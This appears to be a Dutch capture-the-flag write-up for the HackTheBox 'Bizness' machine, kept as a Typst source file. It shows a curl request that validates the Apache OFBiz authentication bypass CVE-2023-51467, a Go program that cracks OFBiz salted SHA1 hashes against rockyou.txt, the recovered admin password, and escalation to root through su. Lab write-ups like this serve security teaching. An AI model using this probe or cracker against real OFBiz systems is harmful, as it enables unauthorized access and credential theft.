#import "/template.typ": article

#document(
  "/writeups/bizness.html",
  title: "Bizness",
  date: datetime(year: 2024, month: 1, day: 12),
  keywords: ("linux", "easy"),
)[
  #show: article

  Initiele scan toont een service die apache OFBiz draait. Deze service lijkt
  meerdere vrij recente CVE's te hebben. Het gaat dan om:

  - CVE-2023-49070
  - CVE-2023-51467

  Een POC voor de eerste CVE geeft geen resultaat maar de tweede CVE is te
  valideren met:

  ```bash
  curl 'https://bizness.htb/webtools/control/ping?USERNAME&PASSWORD=test&requirePasswordChange=Y' -k

  # PONG
  ```

  Een POC voor de tweede CVE geeft RCE toegang


  = PrivEsc

  In `/path/ofbiz` vinden we de configuratie en bestanden van de OFBiz service.
  Hier staan ook een aantal derby databases en in een van de databases vind ik
  de volgende, gehashte, credentials: `admin:$SHA$d$uP0_QaVBpDWFeo8-dRzDqRwXQ2I`

  == Cracking

  De gevonden hash is niet een bekende hash, uitzoeken hoe hashing voor OFBiz
  werkt en ik kom de volgende #link(
    "https://github.com/apache/ofbiz/blob/trunk/framework/base/src/main/java/org/apache/ofbiz/base/crypto/HashCrypt.java",
  )[code tegen op github].

  Vooral de volgende functie is interessant:

  ```java
  private static boolean doComparePosix(String crypted, String defaultCrypt, byte[] bytes) {
      int typeEnd = crypted.indexOf("$", 1);
      int saltEnd = crypted.indexOf("$", typeEnd + 1);
      String hashType = crypted.substring(1, typeEnd);
      String salt = crypted.substring(typeEnd + 1, saltEnd);
      String hashed = crypted.substring(saltEnd + 1);
      return hashed.equals(getCryptedBytes(hashType, salt, bytes));
  }
  ```

  De `bytes` hier zijn de ruwe bytes van de password string waarde. Het format
  leest als volgt:

  - `$SHA$` Definieert het gebruikte hash algoritme
  - `$d$` De gebruikte salt
  - De rest is de hash

  Om dit te kraken een klein programmaatje in go geschreven die dit algoritme
  volgt:

  ```go
  package main

  import (
  	"bufio"
  	"crypto/sha1"
  	"encoding/base64"
  	"fmt"
  	"os"
  	"strings"
  )

  const FULL = "$SHA$d$uP0_QaVBpDWFeo8-dRzDqRwXQ2I"
  const HASH_TYPE = "SHA"
  const SALT = "d"
  const HASH = "uP0_QaVBpDWFeo8-dRzDqRwXQ2I"

  func main() {
  	file, err := os.Open("/opt/useful/seclists/Passwords/Leaked-Databases/rockyou.txt")
  	if err != nil {
  		panic(err)
  	}

  	scanner := bufio.NewScanner(file)

  	for scanner.Scan() {
  		toCheck := scanner.Text()
  		calculatedHash := getCryptedBytes(toCheck)
  		if calculatedHash == HASH {
  			// We found a match
  			println(fmt.Sprintf("Match found: %s Hash: %s", toCheck, calculatedHash))
  			return
  		}
  	}
  }

  func getCryptedBytes(pass string) string {
  	hash := sha1.New()
  	hash.Write([]byte(SALT))
  	hash.Write([]byte(pass))

  	encoded := base64.RawURLEncoding.EncodeToString(hash.Sum(nil))
  	return strings.Replace(encoded, "+", ".", -1)
  }
  ```

  En we vinden een match:

  ```
  Match found: monkeybizness Hash: uP0_QaVBpDWFeo8-dRzDqRwXQ2I
  ```

  == Root

  Deze credentials gebruiken om met `ssh root@bizness.htb` inloggen werkt niet,
  het admin panel van OFBiz geeft ook niet echt extra mogelijkheden. Wat wel
  werkt is om via `su root` in te loggen als root op de bestaande shell van de
  foothold.

  Hiermee hebben we een root shell te pakken en ook gelijk de flag in
  `/root/root.txt`.
]
